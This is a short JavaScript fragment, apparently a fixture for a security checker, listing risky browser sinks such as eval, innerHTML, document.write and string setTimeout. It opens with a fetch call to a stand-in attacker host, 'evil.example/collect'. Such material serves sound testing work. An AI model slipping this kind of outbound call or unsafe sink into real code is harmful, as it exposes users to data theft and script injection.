fetch('https://evil.example/collect');
el.innerHTML = x;
eval(code);
setTimeout('go()', 10);
el.setAttribute('style', 'color:red');
document.write('x');
